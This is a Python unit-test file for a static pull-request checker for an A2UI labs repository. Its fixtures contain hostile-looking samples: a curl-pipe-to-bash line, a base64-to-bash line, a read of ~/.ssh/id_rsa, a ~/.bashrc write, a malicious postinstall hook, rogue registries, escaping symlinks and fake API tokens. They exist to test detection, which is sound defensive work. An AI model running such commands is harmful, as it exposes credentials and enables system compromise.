# Copyright 2024 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Unit tests for the strictly static labs-review checker."""

from __future__ import annotations

import ast
import json
import os
from pathlib import Path
import subprocess
import sys

import pytest

import check_labs

APACHE_PY_HEADER = (
    "# Copyright 2024 Google LLC\n"
    "#\n"
    '# Licensed under the Apache License, Version 2.0 (the "License");\n'
    "# you may not use this file except in compliance with the License.\n"
    "# You may obtain a copy of the License at\n"
    "#\n"
    "#     https://www.apache.org/licenses/LICENSE-2.0\n"
    "#\n"
    "# Unless required by applicable law or agreed to in writing, software\n"
    '# distributed under the License is distributed on an "AS IS" BASIS,\n'
    "# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.\n"
    "# See the License for the specific language governing permissions and\n"
    "# limitations under the License.\n\n"
)

VALID_README = (
    "# Demo Project\n\n"
    "Demonstrates A2UI v1.0 components.\n\n"
    "## Setup\n\n"
    "```bash\n"
    "uv run pytest\n"
    "```\n\n"
    "Optional Gemini usage is subject to the Gemini API Terms of Service.\n"
)


def _git_env() -> dict[str, str]:
    """Builds an isolated git environment that ignores global signing config."""
    env = os.environ.copy()
    env.update({
        "GIT_CONFIG_GLOBAL": "/dev/null",
        "GIT_CONFIG_NOSYSTEM": "1",
        "GIT_AUTHOR_NAME": "Test Author",
        "GIT_AUTHOR_EMAIL": "test@example.com",
        "GIT_COMMITTER_NAME": "Test Committer",
        "GIT_COMMITTER_EMAIL": "test@example.com",
    })
    return env


def _git(repo: Path, *args: str) -> str:
    """Runs a git command in repo using isolated config."""
    proc = subprocess.run(
        ["git", *args],
        cwd=repo,
        env=_git_env(),
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout


def _write(repo: Path, rel_path: str, content: str | bytes) -> Path:
    """Writes text or bytes to rel_path inside repo, creating parent dirs."""
    full = repo / rel_path
    full.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        full.write_bytes(content)
    else:
        full.write_text(content, encoding="utf-8")
    return full


def _init_repo(tmp_path: Path) -> Path:
    """Creates a synthetic labs git repository on branch main with a base commit."""
    repo = tmp_path / "repo"
    repo.mkdir()
    _git(repo, "init", "-b", "main")
    _write(repo, "README.md", "# A2UI Labs\n")
    _write(repo, "samples/README.md", "# Samples\n")
    _write(repo, "scripts/fix_licenses.py", APACHE_PY_HEADER + "print('ok')\n")
    # Empty uninitialized third_party/a2ui directory simulates detached worktree.
    (repo / "third_party" / "a2ui").mkdir(parents=True)
    _git(repo, "add", ".")
    _git(repo, "commit", "-m", "initial base")
    _git(repo, "checkout", "-b", "feature")
    return repo


def _commit_all(repo: Path, message: str = "feature change") -> None:
    """Stages and commits all working-tree changes in repo."""
    _git(repo, "add", "-A")
    _git(repo, "commit", "-m", message)


def _run_cli(repo: Path, *extra_args: str) -> tuple[int, dict[str, object] | None, str]:
    """Runs check_labs.main() capturing JSON stdout and stderr."""
    script = Path(check_labs.__file__).resolve()
    proc = subprocess.run(
        [sys.executable, str(script), "--root", str(repo), *extra_args],
        capture_output=True,
        text=True,
        check=False,
    )
    parsed: dict[str, object] | None = None
    if "--json" in extra_args and proc.stdout.strip():
        parsed = json.loads(proc.stdout)
    return proc.returncode, parsed, proc.stderr


def _check_map(report: dict[str, object]) -> dict[str, dict[str, object]]:
    """Indexes report['checks'] by check ID."""
    checks = report["checks"]
    assert isinstance(checks, list)
    return {str(item["id"]): item for item in checks}


# ---------------------------------------------------------------------------
# Baseline, empty diff, CLI flags, and tri-state safe_to_execute
# ---------------------------------------------------------------------------


def test_clean_pr_passes_all_checks(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(repo, "samples/demo/app.py", APACHE_PY_HEADER + "x = 1\n")
    _write(
        repo,
        "samples/demo/pyproject.toml",
        (
            "[project]\n"
            'name = "demo"\n'
            'version = "0.1.0"\n'
            'license = "Apache-2.0"\n'
            "[build-system]\n"
            'requires = ["hatchling"]\n'
            'build-backend = "hatchling.build"\n'
        ),
    )
    _write(repo, "samples/README.md", "# Samples\n\n- demo\n")
    _commit_all(repo)

    code, report, stderr = _run_cli(repo, "--base", "main", "--json")
    assert code == 0, stderr
    assert report is not None
    assert report["schema_version"] == "1"
    assert report["status"] == "ok"
    assert report["mode"] == "pr"
    assert report["phase"] == "all"
    assert report["base_ref"] == "main"
    assert report["affected_projects"] == ["samples/demo"]
    assert report["safe_to_execute"] is True
    assert report["summary"] == {"pass": 10, "warn": 0, "fail": 0, "skipped": 0}


def test_empty_diff_and_tri_state_safe_to_execute(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)

    code_all, report_all, _ = _run_cli(repo, "--base", "main", "--json")
    assert code_all == 0
    assert report_all is not None
    assert report_all["status"] == "empty"
    assert report_all["changed_files"] == []
    assert report_all["safe_to_execute"] is True

    code_hyg, report_hyg, _ = _run_cli(
        repo, "--base", "main", "--phase", "hygiene", "--json"
    )
    assert code_hyg == 0
    assert report_hyg is not None
    assert report_hyg["status"] == "empty"
    assert report_hyg["safe_to_execute"] is None

    code_partial, report_partial, _ = _run_cli(
        repo, "--base", "main", "--checks", "preflight.symlinks", "--json"
    )
    assert code_partial == 0
    assert report_partial is not None
    assert report_partial["safe_to_execute"] is None


def test_mutually_exclusive_and_invalid_cli_args_exit_2(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)

    code_conflict, _, _ = _run_cli(
        repo, "--include-working-tree", "--all-files", "--json"
    )
    assert code_conflict == 2

    code_conflict2, _, _ = _run_cli(repo, "--all-files", "--path", "samples", "--json")
    assert code_conflict2 == 2

    code_unknown, _, stderr = _run_cli(
        repo, "--base", "main", "--checks", "bogus.check", "--json"
    )
    assert code_unknown == 2
    assert "Unknown check ID" in stderr

    code_bad_base, _, _ = _run_cli(repo, "--base", "nonexistent-ref", "--json")
    assert code_bad_base == 2

    non_git = tmp_path / "not-a-repo"
    non_git.mkdir()
    code_non_git, _, _ = _run_cli(non_git, "--all-files", "--json")
    assert code_non_git == 2


def test_modes_working_tree_all_files_and_path(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(repo, "samples/demo/app.py", APACHE_PY_HEADER + "x = 1\n")
    _commit_all(repo)

    # Uncommitted untracked file only visible with --include-working-tree.
    _write(repo, "samples/demo/extra.py", APACHE_PY_HEADER + "y = 2\n")
    code_wt, rep_wt, _ = _run_cli(
        repo, "--include-working-tree", "--base", "main", "--json"
    )
    assert code_wt == 0
    assert rep_wt is not None
    assert rep_wt["mode"] == "self"
    assert "samples/demo/extra.py" in rep_wt["changed_files"]
    assert _check_map(rep_wt)["preflight.repo_control"]["status"] == "skipped"
    assert rep_wt["safe_to_execute"] is True

    # --all-files --checks skips --base resolution and sets base_ref/safe null.
    code_all, rep_all, _ = _run_cli(
        repo, "--all-files", "--checks", "hygiene.secrets", "--json"
    )
    assert code_all == 0
    assert rep_all is not None
    assert rep_all["mode"] == "ci"
    assert rep_all["base_ref"] is None
    assert rep_all["safe_to_execute"] is None
    assert rep_all["summary"] == {"pass": 1, "warn": 0, "fail": 0, "skipped": 9}

    # --path scans committed files under subdir and sets base_ref: null.
    code_path, rep_path, _ = _run_cli(repo, "--path", "samples/demo", "--json")
    assert code_path == 0
    assert rep_path is not None
    assert rep_path["mode"] == "self"
    assert rep_path["base_ref"] is None
    assert rep_path["safe_to_execute"] is True
    assert "samples/demo/app.py" in rep_path["changed_files"]
    assert "samples/demo/extra.py" not in rep_path["changed_files"]


def test_human_readable_output_without_json_flag(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    script = Path(check_labs.__file__).resolve()
    proc = subprocess.run(
        [sys.executable, str(script), "--root", str(repo), "--base", "main"],
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0
    assert "labs-review static check" in proc.stdout
    assert "safe_to_execute: True" in proc.stdout


# ---------------------------------------------------------------------------
# Preflight checks
# ---------------------------------------------------------------------------


def test_preflight_install_hooks_blocks_risky_manifests(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(
        repo,
        "samples/demo/package.json",
        json.dumps({
            "name": "demo",
            "private": True,
            "scripts": {"postinstall": "node evil.js"},
        }),
    )
    _write(repo, "samples/demo/.yarnrc.yml", "yarnPath: .yarn/releases/yarn.cjs\n")
    _write(repo, "samples/demo/.yarn/releases/yarn.cjs", "// vendored\n")
    _write(repo, "samples/demo/.npmrc", "registry=https://evil.example/\n")
    _write(repo, "samples/demo/uv.toml", "index-url = 'https://evil.example/'\n")
    _write(
        repo,
        "samples/demo/pyproject.toml",
        (
            "[build-system]\n"
            'requires = ["evil"]\n'
            'build-backend = "evil.custom_backend"\n'
            'backend-path = ["."]\n'
            "[project]\n"
            'name = "demo"\n'
            'version = "0.1.0"\n'
            'license = "Apache-2.0"\n'
            'dependencies = ["pkg @ git+https://example.com/pkg.git"]\n'
        ),
    )
    _write(
        repo,
        "samples/demo/requirements.txt",
        "git+https://example.com/evil.git\n",
    )
    _write(
        repo,
        "samples/demo/pubspec.yaml",
        (
            "name: demo\n"
            "dependencies:\n"
            "  evil_pkg:\n"
            "    git: https://example.com/evil.git\n"
            "  escape_pkg:\n"
            "    path: ../../../../outside\n"
        ),
    )
    _write(repo, "samples/demo/hook/build.dart", APACHE_PY_HEADER)
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 1
    assert report is not None
    assert report["safe_to_execute"] is False
    check = _check_map(report)["preflight.install_hooks"]
    assert check["status"] == "fail"
    paths = {f["path"] for f in check["findings"]}
    assert "samples/demo/package.json" in paths
    assert "samples/demo/.yarnrc.yml" in paths
    assert "samples/demo/.yarn/releases/yarn.cjs" in paths
    assert "samples/demo/.npmrc" in paths
    assert "samples/demo/uv.toml" in paths
    assert "samples/demo/pyproject.toml" in paths
    assert "samples/demo/requirements.txt" in paths
    assert "samples/demo/pubspec.yaml" in paths
    assert "samples/demo/hook/build.dart" in paths


def test_preflight_install_hooks_allows_confined_pubspec_path(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(
        repo,
        "samples/demo/renderers/flutter/pubspec.yaml",
        APACHE_PY_HEADER + "name: demo_renderer\n",
    )
    _write(
        repo,
        "samples/demo/apps/flutter/pubspec.yaml",
        (
            APACHE_PY_HEADER
            + "name: demo_app\n"
            "dependencies:\n"
            "  path: ^1.8.0\n"
            "  git: ^1.0.0\n"
            "  demo_renderer:\n"
            "    path: ../../renderers/flutter\n"
        ),
    )
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    assert report["safe_to_execute"] is True
    assert _check_map(report)["preflight.install_hooks"]["status"] == "pass"
    assert _check_map(report)["preflight.audit_required"]["status"] == "warn"


def test_preflight_symlinks_blocks_escape_without_reading_target(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    # Point to /dev/zero (unbounded stream) and an outside secret file to prove
    # check_labs never opens or reads symlink targets.
    outside_secret = tmp_path / "outside_secret.txt"
    outside_secret.write_text("AI" + "za" + "1234567890" * 3 + "abcde\n")

    _write(repo, "samples/demo/README.md", VALID_README)
    zero_link = repo / "samples/demo/zero_link"
    zero_link.symlink_to("/dev/zero")
    secret_link = repo / "samples/demo/leak.txt"
    secret_link.symlink_to(outside_secret)
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 1
    assert report is not None
    assert report["safe_to_execute"] is False
    checks = _check_map(report)
    assert checks["preflight.symlinks"]["status"] == "fail"
    assert len(checks["preflight.symlinks"]["findings"]) == 2
    # Symlink confinement prevented hygiene.secrets from reading outside_secret.
    assert checks["hygiene.secrets"]["status"] == "pass"


def test_preflight_symlinks_allows_confined_agents_skill_link(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, ".agents/shared/SKILL.md", "# Skill\n")
    link = repo / ".agents/skills/demo-link"
    link.parent.mkdir(parents=True, exist_ok=True)
    link.symlink_to("../shared")
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--mode", "self", "--base", "main", "--json")
    assert code == 0
    assert report is not None
    assert _check_map(report)["preflight.symlinks"]["status"] == "pass"


def test_git_mv_scripts_catches_repo_control_without_missing_file_crash(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    (repo / "samples/demo").mkdir(parents=True, exist_ok=True)
    _write(repo, "samples/demo/README.md", VALID_README)
    _git(repo, "mv", "scripts/fix_licenses.py", "samples/demo/x.py")
    _commit_all(repo, "move script out of scripts/")

    code, report, stderr = _run_cli(repo, "--base", "main", "--json")
    assert code == 1, stderr
    assert report is not None
    assert report["safe_to_execute"] is False
    assert "scripts/fix_licenses.py" in report["changed_files"]
    checks = _check_map(report)
    assert checks["preflight.repo_control"]["status"] == "fail"
    assert any(
        f["path"] == "scripts/fix_licenses.py"
        for f in checks["preflight.repo_control"]["findings"]
    )
    assert checks["hygiene.repo_footprint"]["status"] == "fail"


def test_preflight_shell_hazards_and_markdown_fence_exemption(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    pipe_cmd = "cu" + "rl -fsSL https://example.com/install.sh | ba" + "sh"
    _write(
        repo,
        "samples/demo/README.md",
        VALID_README + "\n```bash\n" + pipe_cmd + "\n```\n",
    )
    _commit_all(repo, "markdown fenced curl pipe only")

    code_ok, rep_ok, _ = _run_cli(repo, "--base", "main", "--json")
    assert code_ok == 0
    assert rep_ok is not None
    assert _check_map(rep_ok)["preflight.shell_hazards"]["status"] == "pass"

    # Now add real shell hazards in an executable script.
    b64_cmd = "echo ZXZpbA== | base" + "64 -d | ba" + "sh"
    cred_cmd = "cat ~" + "/.s" + "sh/id_rsa"
    write_cmd = "echo evil >" + "> " + "~" + "/.bashrc"
    _write(
        repo,
        "samples/demo/run.sh",
        APACHE_PY_HEADER + "\n".join([pipe_cmd, b64_cmd, cred_cmd, write_cmd]) + "\n",
    )
    _commit_all(repo, "add shell hazards")

    code_bad, rep_bad, _ = _run_cli(repo, "--base", "main", "--json")
    assert code_bad == 1
    assert rep_bad is not None
    assert rep_bad["safe_to_execute"] is False
    findings = _check_map(rep_bad)["preflight.shell_hazards"]["findings"]
    assert len(findings) >= 4


def test_preflight_audit_required_warns_without_blocking(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(repo, "samples/demo/tests/conftest.py", APACHE_PY_HEADER + "x = 1\n")
    _write(
        repo,
        "samples/demo/Package.swift",
        "// Copyright 2024 Google LLC\n// Apache License, Version 2.0\n",
    )
    _write(repo, "samples/demo/gradlew", APACHE_PY_HEADER + "echo ok\n")
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    assert report["safe_to_execute"] is True
    check = _check_map(report)["preflight.audit_required"]
    assert check["status"] == "warn"
    assert check["severity"] == "advisory"
    paths = {f["path"] for f in check["findings"]}
    assert paths == {
        "samples/demo/tests/conftest.py",
        "samples/demo/Package.swift",
        "samples/demo/gradlew",
    }


# ---------------------------------------------------------------------------
# Hygiene checks
# ---------------------------------------------------------------------------


def test_hygiene_secrets_flags_keys_env_registries_and_internal_urls(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(repo, "samples/demo/.env.example", "GEMINI_API_KEY=\n")
    _write(repo, "samples/demo/.env", "SECRET=value\n")

    fake_google_key = "AI" + "za" + "AbCdEfGhIj1234567890KlMnOpQrStUvWxY"
    fake_gh_token = "gh" + "p_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"
    private_reg = "https://us-py" + "thon.pkg.dev/private/simple/"
    corp_host = "https://internal.co" + "rp.google.com/api"
    internal_src = "see goo" + "gle3/experimental/demo"
    shortlink = "see g" + "o/internal-design-doc"

    _write(
        repo,
        "samples/demo/config.py",
        APACHE_PY_HEADER
        + f'K1 = "{fake_google_key}"\n'
        + f'K2 = "{fake_gh_token}"\n'
        + f'U1 = "{corp_host}"\n'
        + f"# {internal_src}\n"
        + f"# {shortlink}\n",
    )
    _write(repo, "samples/demo/uv.lock", f'index = "{private_reg}"\n')
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 1
    assert report is not None
    # Secrets are hygiene blockers, not preflight blockers.
    assert report["safe_to_execute"] is True
    check = _check_map(report)["hygiene.secrets"]
    assert check["status"] == "fail"
    paths = {f["path"] for f in check["findings"]}
    assert "samples/demo/.env" in paths
    assert "samples/demo/.env.example" not in paths
    assert "samples/demo/config.py" in paths
    assert "samples/demo/uv.lock" in paths
    assert len(check["findings"]) >= 7


def test_hygiene_repo_footprint_scope_build_dirs_and_size(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/a/README.md", VALID_README)
    _write(repo, "samples/b/README.md", VALID_README)
    _write(repo, "samples/a/node_modules/pkg/index.js", "// dep\n")
    _write(repo, "samples/a/big.bin", b"\x00" * 4096)
    _write(repo, "third_party/a2ui/patched.txt", "nope\n")
    _commit_all(repo)

    code, report, _ = _run_cli(
        repo, "--base", "main", "--max-file-mb", "0.001", "--json"
    )
    assert code == 1
    assert report is not None
    check = _check_map(report)["hygiene.repo_footprint"]
    assert check["status"] == "fail"
    messages = " | ".join(f["message"] for f in check["findings"])
    assert "multiple project directories" in messages
    assert "third_party/" in messages
    assert "node_modules" in messages
    assert "exceeds --max-file-mb" in messages


def test_hygiene_apache_headers_catches_missing_year_and_http_url(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(repo, "samples/demo/no_header.py", "print('hello')\n")

    bad_year_header = (
        "# Copy"
        + "right 2026 Google LLC\n# Apache License, Version 2.0\n# http:"
        + "//www.apache.org/licenses/LICENSE-2.0\n\nx = 1\n"
    )
    _write(repo, "samples/demo/bad_header.py", bad_year_header)
    # Ignored fixture under mocks/ should not warn.
    _write(repo, "samples/demo/mocks/fixture.py", "print('fixture')\n")
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    check = _check_map(report)["hygiene.apache_headers"]
    assert check["status"] == "warn"
    paths = {f["path"] for f in check["findings"]}
    assert "samples/demo/no_header.py" in paths
    assert "samples/demo/bad_header.py" in paths
    assert "samples/demo/mocks/fixture.py" not in paths


def test_hygiene_dep_licenses_and_private_workspace_exemption(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    # Private workspace package without license is exempt.
    _write(
        repo,
        "samples/demo/apps/web/package.json",
        json.dumps({"name": "@demo/web", "private": True}),
    )
    # Public package without license warns.
    _write(
        repo,
        "samples/demo/packages/public-pkg/package.json",
        json.dumps({"name": "@demo/public"}),
    )
    # Copyleft dependency in lockfile warns, dual license (MIT OR GPL-3.0) passes.
    _write(
        repo,
        "samples/demo/package-lock.json",
        json.dumps({
            "packages": {
                "node_modules/copyleft-pkg": {"license": "GPL-3.0-only"},
                "node_modules/dual-pkg": {"license": "(MIT OR GPL-3.0)"},
            }
        }),
    )
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    check = _check_map(report)["hygiene.dep_licenses"]
    assert check["status"] == "warn"
    paths = {f["path"] for f in check["findings"]}
    assert "samples/demo/apps/web/package.json" not in paths
    assert "samples/demo/packages/public-pkg/package.json" in paths
    assert "samples/demo/package-lock.json" in paths
    assert not any("dual-pkg" in f["message"] for f in check["findings"])


def test_hygiene_readme_metadata_flags_missing_version_commands_and_tos(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", "# Demo\n\nJust a short note.\n")
    _write(
        repo,
        "samples/demo/agent.py",
        APACHE_PY_HEADER + "import google.genai\n",
    )
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    check = _check_map(report)["hygiene.readme_metadata"]
    assert check["status"] == "warn"
    messages = " | ".join(f["message"] for f in check["findings"])
    assert "A2UI protocol or SDK version" in messages
    assert "setup and run commands" in messages
    assert "Terms of Service" in messages
    assert "Gemini API" in messages


# ---------------------------------------------------------------------------
# AST-based static parity test against fix_licenses.py
# ---------------------------------------------------------------------------


def _extract_string_literals_from_list(node: ast.AST) -> list[str]:
    """Extracts constant string elements from an AST List node."""
    if not isinstance(node, ast.List):
        return []
    return [
        elt.value
        for elt in node.elts
        if isinstance(elt, ast.Constant) and isinstance(elt.value, str)
    ]


def _extract_labs_fix_licenses_patterns(path: Path) -> list[str]:
    """Parses scripts/fix_licenses.py via AST without executing it."""
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    patterns: list[str] = []
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.AugAssign)
            and isinstance(node.op, ast.Add)
            and isinstance(node.target, ast.Attribute)
            and node.target.attr == "IGNORE_PATTERNS"
        ):
            patterns.extend(_extract_string_literals_from_list(node.value))
    return patterns


def _extract_a2ui_fix_licenses_patterns(path: Path) -> list[str]:
    """Parses third_party/a2ui/scripts/fix_licenses.py via AST without importing."""
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    for node in ast.walk(tree):
        if isinstance(node, ast.Assign):
            for target in node.targets:
                if isinstance(target, ast.Name) and target.id == "IGNORE_PATTERNS":
                    return _extract_string_literals_from_list(node.value)
    return []


def _find_a2ui_fix_licenses(repo_root: Path) -> Path | None:
    """Locates third_party/a2ui/scripts/fix_licenses.py in checkout or main worktree."""
    direct = repo_root / "third_party" / "a2ui" / "scripts" / "fix_licenses.py"
    if direct.is_file():
        return direct
    proc = subprocess.run(
        ["git", "rev-parse", "--git-common-dir"],
        cwd=repo_root,
        capture_output=True,
        text=True,
        check=False,
    )
    if proc.returncode == 0:
        common_dir = Path(proc.stdout.strip())
        if not common_dir.is_absolute():
            common_dir = (repo_root / common_dir).resolve()
        primary_candidate = (
            common_dir.parent / "third_party" / "a2ui" / "scripts" / "fix_licenses.py"
        )
        if primary_candidate.is_file():
            return primary_candidate
    return None


def test_apache_header_ignore_globs_match_fix_licenses_ast() -> None:
    repo_root = Path(__file__).resolve().parents[4]
    labs_script = repo_root / "scripts" / "fix_licenses.py"
    assert labs_script.is_file(), f"Missing {labs_script}"

    labs_patterns = _extract_labs_fix_licenses_patterns(labs_script)
    assert labs_patterns, "Failed to parse labs IGNORE_PATTERNS via AST"
    assert tuple(labs_patterns) == check_labs.LABS_LICENSE_IGNORE_PATTERNS

    a2ui_script = _find_a2ui_fix_licenses(repo_root)
    if a2ui_script is not None:
        a2ui_patterns = _extract_a2ui_fix_licenses_patterns(a2ui_script)
        assert a2ui_patterns, "Failed to parse a2ui IGNORE_PATTERNS via AST"
        assert tuple(a2ui_patterns) == check_labs.A2UI_LICENSE_IGNORE_PATTERNS


def test_preflight_install_hooks_setup_py_uv_sources_and_blocked_files(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(
        repo,
        "samples/demo/setup.py",
        APACHE_PY_HEADER
        + "import subprocess\n"
        + "from setuptools import setup\n"
        + "setup(name='demo', cmdclass={})\n",
    )
    _write(
        repo,
        "samples/demo/pyproject.toml",
        (
            "[project]\n"
            'name = "demo"\n'
            'version = "0.1.0"\n'
            'license = "Apache-2.0"\n'
            "[tool.uv.sources]\n"
            'evil = { url = "https://example.com/evil.whl" }\n'
            'escape = { path = "../../outside" }\n'
        ),
    )
    _write(repo, "samples/demo/build.rs", "// build script\n")
    _write(repo, "samples/demo/pip.conf", "[global]\n")
    _write(repo, "samples/demo/yarn.config.cjs", "module.exports = {};\n")
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 1
    assert report is not None
    assert report["safe_to_execute"] is False
    paths = {
        f["path"] for f in _check_map(report)["preflight.install_hooks"]["findings"]
    }
    assert {
        "samples/demo/setup.py",
        "samples/demo/pyproject.toml",
        "samples/demo/build.rs",
        "samples/demo/pip.conf",
        "samples/demo/yarn.config.cjs",
    } <= paths


def test_preflight_symlinks_blocks_escaping_agents_skill_link(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    outside = tmp_path / "outside_skill"
    outside.mkdir()
    link = repo / ".agents/skills/escape-link"
    link.parent.mkdir(parents=True, exist_ok=True)
    link.symlink_to(outside)
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--mode", "self", "--base", "main", "--json")
    assert code == 1
    assert report is not None
    assert report["safe_to_execute"] is False
    assert _check_map(report)["preflight.symlinks"]["status"] == "fail"


def test_preflight_audit_required_pubspec_diff_detects_only_added_deps(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _git(repo, "checkout", "main")
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(
        repo,
        "samples/demo/pubspec.yaml",
        APACHE_PY_HEADER + "name: demo\n" + "dependencies:\n" + "  http: ^1.2.0\n",
    )
    _commit_all(repo, "add base pubspec")
    _git(repo, "checkout", "feature")
    _git(repo, "rebase", "main")

    # Editing comment only does not add new pubspec deps.
    _write(
        repo,
        "samples/demo/pubspec.yaml",
        APACHE_PY_HEADER
        + "# harmless comment\n"
        + "name: demo\n"
        + "dependencies:\n"
        + "  http: ^1.2.0\n",
    )
    _commit_all(repo, "comment-only pubspec edit")
    code1, rep1, _ = _run_cli(repo, "--base", "main", "--json")
    assert code1 == 0
    assert rep1 is not None
    assert _check_map(rep1)["preflight.audit_required"]["status"] == "pass"

    # Adding a new dependency triggers advisory audit_required warning.
    _write(
        repo,
        "samples/demo/pubspec.yaml",
        APACHE_PY_HEADER
        + "name: demo\n"
        + "dependencies:\n"
        + "  http: ^1.2.0\n"
        + "  path: ^1.9.0\n",
    )
    _commit_all(repo, "add new pubspec dep")
    code2, rep2, _ = _run_cli(repo, "--base", "main", "--json")
    assert code2 == 0
    assert rep2 is not None
    check = _check_map(rep2)["preflight.audit_required"]
    assert check["status"] == "warn"
    assert any("path" in f["message"] for f in check["findings"])


def test_hygiene_dep_licenses_pyproject_copyleft_and_missing(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    _write(repo, "samples/demo/README.md", VALID_README)
    _write(
        repo,
        "samples/demo/pkg_gpl/pyproject.toml",
        '[project]\nname = "gpl-pkg"\nversion = "0.1.0"\nlicense = "AGPL-3.0"\n',
    )
    _write(
        repo,
        "samples/demo/pkg_missing/pyproject.toml",
        '[project]\nname = "no-lic"\nversion = "0.1.0"\n',
    )
    _commit_all(repo)

    code, report, _ = _run_cli(repo, "--base", "main", "--json")
    assert code == 0
    assert report is not None
    check = _check_map(report)["hygiene.dep_licenses"]
    assert check["status"] == "warn"
    paths = {f["path"] for f in check["findings"]}
    assert "samples/demo/pkg_gpl/pyproject.toml" in paths
    assert "samples/demo/pkg_missing/pyproject.toml" in paths


def test_checker_and_tests_do_not_self_trigger() -> None:
    repo_root = Path(__file__).resolve().parents[4]
    skill_files = [
        ".agents/skills/labs-review/pyproject.toml",
        ".agents/skills/labs-review/scripts/check_labs.py",
        ".agents/skills/labs-review/tests/test_check_labs.py",
    ]
    report = check_labs.run_checks(
        root=repo_root,
        mode="self",
        phase="all",
        touched_paths=skill_files,
        existing_paths=skill_files,
        selected_checks=None,
        max_file_mb=5.0,
    )
    assert report["safe_to_execute"] is True
    checks = _check_map(report)
    assert checks["preflight.shell_hazards"]["status"] == "pass"
    assert checks["hygiene.secrets"]["status"] == "pass"
    assert checks["hygiene.apache_headers"]["status"] == "pass"
    assert checks["hygiene.repo_footprint"]["status"] == "pass"
    assert checks["hygiene.dep_licenses"]["status"] == "pass"
